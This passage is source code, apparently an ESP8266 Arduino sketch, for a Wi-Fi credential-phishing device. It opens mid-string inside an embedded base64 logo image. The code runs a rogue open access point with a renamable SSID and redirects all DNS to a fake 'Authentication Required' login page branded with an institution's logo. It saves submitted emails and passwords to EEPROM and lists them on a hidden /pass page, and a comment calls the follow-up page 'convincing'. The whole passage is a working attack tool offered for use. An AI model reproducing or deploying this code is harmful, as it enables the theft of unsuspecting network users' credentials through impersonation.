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' width='150' alt='KDU Logo'>"
         "</div>";
}

String index() {
  String body = logoHtml() +
    "<h1>Authentication Required</h1>"
    "<p>Please enter your username and password to continue.</p>"
    "<form action='/post' method='post'>"
      "<div class='form-group'>"
        "<label>Username</label>"
        "<input type='text' name='e' required autofocus>"
      "</div>"
      "<div class='form-group'>"
        "<label>Password</label>"
        "<input type='password' name='p' required>"
      "</div>"
      "<div class='btn-container'>"
        "<button class='btn' type='submit'>Continue</button>"
      "</div>"
    "</form>";
  return pageBuilder(body);
}

String posted() {
  String email = inputArg("e");
  String pass  = inputArg("p");

  // Format the entry
  String entry = "Email: " + email + " | Pass: " + pass + "\n";
  allCreds += "<li><b>Email:</b> " + email + " &nbsp; <b>Pass:</b> " + pass + "</li>";

  // Write to EEPROM
  for (int i = 0; i < (int)entry.length(); i++) {
    EEPROM.write(credsEnd + i, entry[i]);
  }
  credsEnd += entry.length();
  EEPROM.write(credsEnd, '\0');
  EEPROM.commit();

  // Show a convincing "checking credentials" page
  String body = logoHtml() +
    "<h1>Authenticating...</h1>"
    "<p>Please wait while we verify your account.</p>"
    "<p style='margin-top:30px; font-size:14px; color:#666;'>You will be connected to the network shortly.</p>";
  return pageBuilder(body);
}

String credsPage() {
  String body = "<h2 style='margin-bottom:16px'>" + String(CREDS_TITLE) + "</h2>"
    "<ol style='padding-left:18px;font-size:14px;line-height:2'>" + allCreds + "</ol>"
    "<br><center>"
    "<a style='color:#1a73e8;display:block;margin:8px' href='/'>Back</a>"
    "<a style='color:#d93025;display:block;margin:8px' href='/clear'>Clear all</a>"
    "</center>";
  return pageBuilder(body);
}

String ssidPage() {
  String body = "<h2 style='margin-bottom:16px'>Change SSID</h2>"
    "<p style='font-size:14px;margin-bottom:16px'>After changing, reconnect to the new network name.</p>"
    "<form action='/postSSID' method='post'>"
      "<input type='text' name='s' placeholder='New SSID name' style='width:100%;padding:10px;margin-bottom:12px'>"
      "<button class='next-btn' type='submit'>Change SSID</button>"
    "</form>";
  return pageBuilder(body);
}

String postedSSID() {
  String newName = inputArg("s");
  for (int i = 0; i < (int)newName.length(); i++) {
    EEPROM.write(i, newName[i]);
  }
  EEPROM.write(newName.length(), '\0');
  EEPROM.commit();
  WiFi.softAP(newName);
  String body = "<h2>SSID Updated</h2><p style='margin-top:12px'>Now broadcasting as: <b>" + newName + "</b></p>";
  return pageBuilder(body);
}

String clearPage() {
  allCreds  = "";
  credsEnd  = credsStart;
  EEPROM.write(credsEnd, '\0');
  EEPROM.commit();
  String body = "<h2>" + String(CLEAR_TITLE) + "</h2>"
    "<p style='margin-top:12px'>All credentials have been cleared.</p>"
    "<br><center><a style='color:#1a73e8' href='/'>Back</a></center>";
  return pageBuilder(body);
}

// â”€â”€ LED blink â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

void BLINK() {
  for (int i = 0; i < 10; i++) {
    digitalWrite(BUILTIN_LED, i % 2);
    delay(500);
  }
}

// â”€â”€ setup â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

void setup() {
  Serial.begin(115200);
  bootTime = lastActivity = millis();
  EEPROM.begin(512);
  delay(10);

  // First-run check
  String checkValue = "first";
  for (int i = 0; i < (int)checkValue.length(); i++) {
    if (char(EEPROM.read(i + initialCheckLocation)) != checkValue[i]) {
      for (int j = 0; j < (int)checkValue.length(); j++)
        EEPROM.write(j + initialCheckLocation, checkValue[j]);
      EEPROM.write(0, '\0');
      EEPROM.write(credsStart, '\0');
      EEPROM.commit();
      break;
    }
  }

  // Read saved SSID
  String ESSID;
  int i = 0;
  while (EEPROM.read(i) != '\0') { ESSID += char(EEPROM.read(i)); i++; }

  // Read saved credentials
  while (EEPROM.read(credsEnd) != '\0') {
    allCreds += char(EEPROM.read(credsEnd));
    credsEnd++;
  }

  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
  currentSSID = ESSID.length() > 1 ? ESSID.c_str() : SSID_NAME;
  Serial.println("SSID: " + currentSSID);
  WiFi.softAP(currentSSID);

  dnsServer.start(DNS_PORT, "*", APIP);

  webServer.on("/post",     []() { webServer.send(HTTP_CODE, "text/html", posted());    BLINK(); });
  webServer.on("/pass",     []() { webServer.send(HTTP_CODE, "text/html", credsPage()); });
  webServer.on("/ssid",     []() { webServer.send(HTTP_CODE, "text/html", ssidPage());  });
  webServer.on("/postSSID", []() { webServer.send(HTTP_CODE, "text/html", postedSSID()); });
  webServer.on("/clear",    []() { webServer.send(HTTP_CODE, "text/html", clearPage()); });
  webServer.onNotFound(     []() { lastActivity = millis(); webServer.send(HTTP_CODE, "text/html", index()); });
  webServer.begin();

  pinMode(BUILTIN_LED, OUTPUT);
  digitalWrite(BUILTIN_LED, HIGH);
}

// â”€â”€ loop â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

void loop() {
  if ((millis() - lastTick) > TICK_TIMER) { lastTick = millis(); }
  dnsServer.processNextRequest();
  webServer.handleClient();
}

